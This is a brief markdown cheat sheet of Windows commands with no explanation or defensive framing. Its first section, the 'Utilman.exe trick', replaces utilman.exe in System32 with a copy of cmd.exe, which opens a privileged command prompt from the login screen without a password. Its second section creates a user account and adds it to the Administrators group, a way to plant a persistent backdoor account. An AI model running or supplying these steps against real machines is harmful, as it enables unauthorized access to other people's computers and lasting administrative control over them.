## Utilman.exe trick

> C:\

> cd windows\system32

> ren utilman.exe utilman.exe.bak

> copy cmd.exe utilman.exe

## Adding administrative account using cmd

> net user $username $password /add

> net localgroup Administrators $username /add